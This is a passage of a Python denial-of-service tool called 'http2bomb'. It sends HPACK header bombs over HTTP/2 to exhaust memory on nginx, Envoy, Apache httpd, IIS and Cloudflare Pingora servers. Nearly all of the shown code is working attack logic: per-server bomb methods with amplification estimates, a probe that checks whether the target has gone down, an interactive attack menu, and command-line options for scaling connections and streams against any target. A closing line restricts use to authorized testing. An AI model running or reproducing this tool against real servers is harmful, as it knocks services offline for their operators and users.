    Microsoft IIS HPACK bomb - 900-header limit variant, ~68:1 amplification.

    IIS rejects requests with >~910 headers (ENHANCE_YOUR_CALM RST_STREAM),
    so the bomb is capped at 900 headers/stream to stay below the threshold.
    Includes an optional accessibility probe to measure denial-of-service impact.
    Fix status: unpatched as of May 2026.

    --verify: run encoding verification / threshold detection instead of attack.
    """
    if getattr(args, "verify", False):
        iis_verify(host, port, server_name)
        return

    n_conn    = args.connections
    n_streams = args.streams
    n_headers = min(args.headers, 900)
    hold      = args.hold
    drip_int  = args.drip_interval
    no_probe  = getattr(args, "no_probe", False)

    mem_per_stream = n_headers * 68
    mem_total      = n_conn * n_streams * mem_per_stream

    hpack = build_tiny_header_bomb(n_headers, scheme_https=True, authority=server_name)

    print_method_header(
        "iis - Tiny 'a:' header bomb (IIS 900-header variant)", host, port, tls, "~68:1",
        {
            "Connections"        : n_conn,
            "Streams/conn"       : n_streams,
            "Headers/stream"     : f"{n_headers}  (IIS ENHANCE_YOUR_CALM limit: ~910)",
            "HPACK block size"   : f"{len(hpack)} B",
            "Hold"               : f"{hold}s",
            "Drip interval"      : f"{drip_int}s",
            "Accessibility probe": "disabled" if no_probe else "enabled (every 5s)",
            "Est. server mem"    : f"{mem_total/1024/1024:.0f} MB "
                                   f"({mem_total/1024/1024/1024:.2f} GB)",
        }
    )

    probe_results = []
    probe_stop    = threading.Event()
    if not no_probe:
        info("Starting accessibility probe (polling target every 5s)...")
        start_accessibility_probe(host, port, tls, probe_results, probe_stop, interval=5.0)
        time.sleep(1)

    stats = run_attack(host, port, tls, server_name, hpack,
                       n_conn, n_streams, hold, drip_int, 1,
                       args.verbose, "iis")

    probe_stop.set()
    time.sleep(0.5)

    amp = mem_total / max(stats["wire_bytes"], 1)
    print_results(stats, int(mem_total), amp)
    print_probe_results(probe_results)

# ─────────────────────────────────────────────────────────────────────────────
# Method: pingora
# ─────────────────────────────────────────────────────────────────────────────

def method_pingora(args, host: str, port: int, tls: bool, server_name: str):
    """
    Cloudflare Pingora HPACK bomb - tiny 'a:' header, ~62:1 amplification.

    Pingora accounts each header as (name.len + value.len + 32) bytes against a
    16 MiB per-stream decoded-header-list cap, but the real RSS amplification
    comes from Rust h2's BytesMut allocations.

    Supports h2c (cleartext) by default because the Pingora lab ships h2c on
    port 6145. Pass --tls (or provide an https:// URL) for TLS targets.
    Fix status: unpatched as of May 2026.
    """
    n_conn    = args.connections
    n_streams = args.streams
    n_headers = args.headers
    hold      = args.hold
    drip_int  = args.drip_interval

    rss_per_stream = n_headers * (1.9 * 1024 * 1024 / 32_000.0)
    mem_total      = n_conn * n_streams * rss_per_stream

    hpack = build_tiny_header_bomb(n_headers, scheme_https=tls)

    print_method_header(
        f"pingora - Tiny 'a:' header bomb ({'TLS/ALPN h2' if tls else 'h2c cleartext'})",
        host, port, tls, "~62:1",
        {
            "Connections"     : n_conn,
            "Streams/conn"    : n_streams,
            "Headers/stream"  : f"{n_headers:,}",
            "Transport"       : "TLS (ALPN h2)" if tls else "h2c cleartext",
            "HPACK block size": f"{len(hpack)} B",
            "Hold"            : f"{hold}s",
            "Drip interval"   : f"{drip_int}s",
            "Est. RSS"        : f"{mem_total/1024/1024:.0f} MB "
                                f"({mem_total/1024/1024/1024:.2f} GB)",
        }
    )

    stats = run_attack(host, port, tls, server_name, hpack,
                       n_conn, n_streams, hold, drip_int, 1,
                       args.verbose, "pingora")
    amp = mem_total / max(stats["wire_bytes"], 1)
    print_results(stats, int(mem_total), amp)

# ─────────────────────────────────────────────────────────────────────────────
# Target URL / IP Parser
# ─────────────────────────────────────────────────────────────────────────────

def parse_target(raw: str) -> Tuple[str, int, bool, str]:
    """
    Parse a URL or bare IP/host[:port] into (host, port, tls, server_name).

    Accepted formats:
      https://host:port/path    -> TLS, custom port
      http://host:port          -> cleartext h2c
      host:port                 -> TLS assumed (unless --h2c)
      192.168.1.1               -> TLS, port 443
      [::1]:8443                -> IPv6 with port
    """
    raw = raw.strip()
    if "://" in raw:
        p      = urllib.parse.urlparse(raw)
        scheme = p.scheme.lower()
        host   = p.hostname or "127.0.0.1"
        tls    = scheme in ("https", "h2s", "h2")
        port   = p.port or (443 if tls else 80)
        return host, port, tls, host

    if raw.startswith("["):
        bracket_end = raw.find("]")
        host = raw[1:bracket_end]
        rest = raw[bracket_end + 1:]
        port = int(rest.lstrip(":")) if rest.lstrip(":") else 443
        return host, port, True, host

    if raw.count(":") == 1:
        host, port_str = raw.rsplit(":", 1)
        try:
            port = int(port_str)
        except ValueError:
            host, port = raw, 443
    else:
        host, port = raw, 443

    return host, port, True, host

# ─────────────────────────────────────────────────────────────────────────────
# Interactive Method Selector
# ─────────────────────────────────────────────────────────────────────────────

METHODS_MENU = {
    "1": ("nginx",   "nginx    - tiny 'a:' header bomb                   ~70:1"),
    "2": ("envoy",   "envoy    - fat 4 KB cookie crumb bomb           ~5,700:1"),
    "3": ("httpd",   "httpd    - empty cookie crumb quadratic bomb     ~4,000:1"),
    "4": ("iis",     "iis      - tiny 'a:' header, 900-hdr IIS limit     ~68:1"),
    "5": ("pingora", "pingora  - tiny 'a:' header, h2c or TLS            ~62:1"),
    "6": ("all",     "all      - run all five methods sequentially"),
}

def interactive_select() -> str:
    print(f"\n{C.BOLD}Select an attack method:{C.RESET}")
    for key, (_, desc) in METHODS_MENU.items():
        print(f"  [{C.CYAN}{key}{C.RESET}] {desc}")
    print()
    while True:
        try:
            choice = input(f"  Choice [1-6]: ").strip()
        except (EOFError, KeyboardInterrupt):
            print()
            sys.exit(0)
        if choice in METHODS_MENU:
            return METHODS_MENU[choice][0]
        err("Invalid choice - enter a number from 1 to 6.")

# ─────────────────────────────────────────────────────────────────────────────
# Dispatcher
# ─────────────────────────────────────────────────────────────────────────────

DISPATCH = {
    "nginx":   method_nginx,
    "envoy":   method_envoy,
    "httpd":   method_httpd,
    "iis":     method_iis,
    "pingora": method_pingora,
}

def dispatch(method: str, args, host: str, port: int, tls: bool, server_name: str):
    if method == "all":
        for name, fn in DISPATCH.items():
            fn(args, host, port, tls, server_name)
    elif method in DISPATCH:
        DISPATCH[method](args, host, port, tls, server_name)
    else:
        err(f"Unknown method: {method!r}")
        sys.exit(1)

# ─────────────────────────────────────────────────────────────────────────────
# Entry Point
# ─────────────────────────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        prog="http2bomb",
        description="HTTP/2 Bomb - Unified HPACK Bomb + Window Stall Testing Framework\nCreated by Destiny Creates",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
methods:
  nginx    Tiny 'a:' header indexed reference bomb       (~70:1 amplification)
  envoy    Fat 4 KB cookie crumb indexed reference bomb  (~5,700:1 amplification)
  httpd    Empty cookie crumb quadratic-merge bomb       (~4,000:1 amplification)
  iis      Tiny 'a:' header bomb with 900-header limit   (~68:1 amplification)
  pingora  Tiny 'a:' header bomb, supports h2c           (~62:1 amplification)
  all      Run ALL methods sequentially

examples:
  python3 http2bomb.py https://target.com
  python3 http2bomb.py https://target.com --method all -n 2
  python3 http2bomb.py 10.0.0.1:443 --method nginx -n 5 --streams 128 --hold 300
  python3 http2bomb.py 10.0.0.2:443 --method envoy --refs 8192 --cookie-size 4058
  python3 http2bomb.py 10.0.0.3:443 --method httpd --refs 4091 --path /missing
  python3 http2bomb.py 10.0.0.4:443 --method iis --verify
  python3 http2bomb.py 10.0.0.4:443 --method iis -n 2000 --streams 100 --hold 300
  python3 http2bomb.py http://10.0.0.5:80 --method pingora --h2c

FOR AUTHORIZED SECURITY TESTING ON SYSTEMS YOU OWN ONLY.
""")

    parser.add_argument(
        "target",
        help="Target: URL (https://host:port) or IP[:port] or hostname[:port]")
    parser.add_argument(
        "--method", "-m",
        choices=["nginx", "envoy", "httpd", "iis", "pingora", "all"],
        default=None,
        help="Attack method to use (default: interactive prompt)")
    parser.add_argument(
        "-n", "--connections", type=int, default=1,
        help="Concurrent connections (default: 1)")
    parser.add_argument(
        "--streams", type=int, default=128,
        help="Streams per connection (default: 128)")
    parser.add_argument(
        "--hold", type=float, default=120.0,
        help="Memory hold time in seconds (default: 120)")
    parser.add_argument(
        "--drip-interval", type=float, default=50.0,
        help="Seconds between WINDOW_UPDATE drips (default: 50)")
    parser.add_argument(
        "--headers", type=int, default=32000,
        help="Headers per stream - nginx/iis/pingora (default: 32000; IIS caps at 900)")
    parser.add_argument(
        "--refs", type=int, default=8192,
        help="HPACK indexed refs per stream - envoy/httpd (default: 8192)")
    parser.add_argument(
        "--cookie-size", type=int, default=4058,
        help="Cookie value size in bytes - envoy (default: 4058, hard max: 4058)")
    parser.add_argument(
        "--path", default="/missing",
        help="HTTP request path - httpd (default: /missing)")
    parser.add_argument(
        "--verify", action="store_true",
        help="IIS: run encoding verification / threshold detection mode only")
    parser.add_argument(
        "--no-probe", action="store_true",
        help="IIS: disable the accessibility probe during attack")
    parser.add_argument(
        "--h2c", action="store_true",
        help="Force cleartext h2c (no TLS) - useful for Pingora and local labs")
    parser.add_argument(
        "-v", "--verbose", action="store_true",
        help="Verbose per-connection output")
    parser.add_argument(
        "--no-banner", action="store_true",
        help="Suppress the ASCII banner")
    parser.add_argument(
        "--no-preflight", action="store_true",
        help="Skip the HTTP/2 connectivity pre-flight check")

    args = parser.parse_args()

    if not args.no_banner:
        banner()

    try:
        host, port, tls, server_name = parse_target(args.target)
    except Exception as e:
        err(f"Could not parse target {args.target!r}: {e}")
        sys.exit(1)

    if args.h2c:
        tls = False

    info(f"Target      : {host}:{port}  ({'TLS - ALPN h2' if tls else 'h2c cleartext'})")
    info(f"Server name : {server_name}")
    print()

    if not args.no_preflight:
        info("Running HTTP/2 pre-flight connectivity check...")
        ok_flag, detail = probe_h2(host, port, tls, server_name)
        if ok_flag:
            ok(f"Pre-flight passed: {detail}")
        else:
            err(f"Pre-flight failed: {detail}")
            warn("Target may not support HTTP/2 on this port/scheme.")
            warn("Use --no-preflight to skip this check and attempt anyway.")
            warn("Use --h2c if the target uses cleartext HTTP/2 (h2c).")
            try:
                ans = input(f"\n  Continue anyway? [y/N]: ").strip().lower()
            except (EOFError, KeyboardInterrupt):
                sys.exit(0)
            if ans not in ("y", "yes"):
                sys.exit(1)
        print()

    method = args.method
    if method is None:
        method = interactive_select()
    info(f"Method: {C.BOLD}{method.upper()}{C.RESET}\n")

    try:
        dispatch(method, args, host, port, tls, server_name)
    except KeyboardInterrupt:
        print(f"\n{C.YELLOW}[!] Aborted by user.{C.RESET}")
        sys.exit(0)


if __name__ == "__main__":
    main()
